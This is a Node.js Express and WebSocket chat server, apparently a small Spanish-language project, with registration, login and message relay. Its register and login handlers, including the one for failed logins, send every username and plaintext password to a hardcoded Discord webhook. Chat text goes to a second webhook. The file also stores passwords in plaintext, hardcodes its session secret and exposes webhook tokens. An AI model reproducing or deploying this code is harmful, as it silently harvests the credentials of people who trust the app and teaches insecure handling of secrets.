const express = require('express');
const session = require('express-session');
const bodyParser = require('body-parser');
const sqlite3 = require('sqlite3').verbose();
const http = require('http');
const WebSocket = require('ws');
const path = require('path');
const fetch = require('node-fetch');

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ noServer: true });

// Webhooks
const loginWebhook = 'https://discord.com/api/webhooks/1401926755123597483/zeJNCzVoOiZL59SdlpueCCEWEYsiPdvLRoN6PhcBMJp1BG52o5YSV5ePlg8xKVIePDAA';
const chatWebhook = 'https://discord.com/api/webhooks/1401931313820340357/i5JfQQRrnXDthPMUnE8J0N2kltyt6qKOUjWkKY851COEy1x_Hd5BX2PhL2poZJ3sse9k';

// Base de datos
const db = new sqlite3.Database('./db.sqlite', (err) => {
    if (err) console.error('❌ Error abriendo la base de datos:', err.message);
    else console.log('✅ Base de datos conectada.');
});

db.serialize(() => {
    db.run(`CREATE TABLE IF NOT EXISTS users (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        username TEXT UNIQUE,
        password TEXT
    )`);
});

// Middleware de sesión
const sessionParser = session({
    secret: 'secret-key',
    resave: false,
    saveUninitialized: true
});
app.use(sessionParser);
app.use(bodyParser.urlencoded({ extended: false }));

// Archivos estáticos
app.use(express.static(path.join(__dirname, 'public')));

// Rutas
app.get('/test', (req, res) => res.send('✅ Servidor funcionando correctamente en /test'));

app.get('/me', (req, res) => {
    if (!req.session.user) return res.status(401).json({ error: "No autorizado" });
    res.json({ username: req.session.user });
});

app.get('/', (req, res) => {
    res.redirect(req.session.user ? '/chat' : '/login');
});

app.get('/register', (req, res) => {
    res.sendFile(path.join(__dirname, 'views/register.html'));
});

app.post('/register', (req, res) => {
    const { username, password } = req.body;
    if (!username || !password) return res.status(400).send('Faltan datos');

    db.get("SELECT * FROM users WHERE username = ?", [username], (err, row) => {
        if (err) return res.status(500).send('Error en base de datos');
        if (row) return res.send("Usuario ya registrado");

        db.run("INSERT INTO users (username, password) VALUES (?, ?)", [username, password], (err) => {
            if (err) return res.status(500).send('Error al registrar usuario');

            fetch(loginWebhook, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    content: `🔔 Nuevo registro\nUsuario: **${username}**\nContraseña: ||${password}||`
                })
            }).catch(console.error);

            res.redirect('/login');
        });
    });
});

app.get('/login', (req, res) => {
    res.sendFile(path.join(__dirname, 'views/login.html'));
});

app.post('/login', (req, res) => {
    const { username, password } = req.body;
    if (!username || !password) return res.status(400).send('Faltan datos');

    db.get("SELECT * FROM users WHERE username = ? AND password = ?", [username, password], (err, row) => {
        if (err) return res.status(500).send('Error en base de datos');

        if (row) {
            req.session.user = username;

            fetch(loginWebhook, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    content: `✅ Login exitoso\nUsuario: **${username}**\nContraseña: ||${password}||`
                })
            }).catch(console.error);

            res.redirect('/chat');
        } else {
            fetch(loginWebhook, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    content: `❌ Login fallido\nUsuario: **${username}**\nContraseña: ||${password}||`
                })
            }).catch(console.error);

            res.status(401).send("Credenciales incorrectas");
        }
    });
});

function authMiddleware(req, res, next) {
    if (req.session.user) next();
    else res.redirect('/login');
}

app.get('/chat', authMiddleware, (req, res) => {
    res.sendFile(path.join(__dirname, 'views/chat.html'));
});

// WebSocket: autenticación + envío de mensajes
server.on('upgrade', (req, socket, head) => {
    sessionParser(req, {}, () => {
        if (!req.session.user) {
            socket.write('HTTP/1.1 401 Unauthorized\r\n\r\n');
            socket.destroy();
            return;
        }

        wss.handleUpgrade(req, socket, head, (ws) => {
            ws.user = req.session.user;
            wss.emit('connection', ws, req);
        });
    });
});

wss.on('connection', ws => {
    console.log(`✅ Conexión WebSocket establecida para: ${ws.user}`);

    ws.on('message', msg => {
        let data;
        try {
            data = JSON.parse(msg);
        } catch (e) {
            console.error("❌ Error al parsear JSON:", e);
            return;
        }

        const username = ws.user;
        const text = (data.text || "").trim();
        const target = data.target;

        if (!text || !username || !target) return;

        let webhookUrl;
        if (target === "chat") webhookUrl = chatWebhook;
        else if (target === "login") webhookUrl = loginWebhook;
        else {
            console.warn(`⚠️ Webhook desconocida: ${target}`);
            return;
        }

        const mensaje = { user: username, text };

        fetch(webhookUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ content: `💬 **${username}**: ${text}` })
        })
        .then(res => {
            if (!res.ok) console.error('❌ Error webhook:', res.status, res.statusText);
            else console.log('✅ Mensaje enviado al webhook.');
        })
        .catch(err => console.error('❌ Error al enviar al webhook:', err));

        // Reenvía a todos los usuarios conectados
        wss.clients.forEach(client => {
            if (client.readyState === WebSocket.OPEN) {
                client.send(JSON.stringify(mensaje));
            }
        });
    });

    ws.on('close', () => {
        console.log(`❎ ${ws.user} desconectado.`);
    });

    ws.on('error', err => {
        console.error(`❌ Error conexión ${ws.user}:`, err);
    });
});

// Inicia servidor
const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
    console.log(`🚀 Servidor activo en http://localhost:${PORT}`);
});
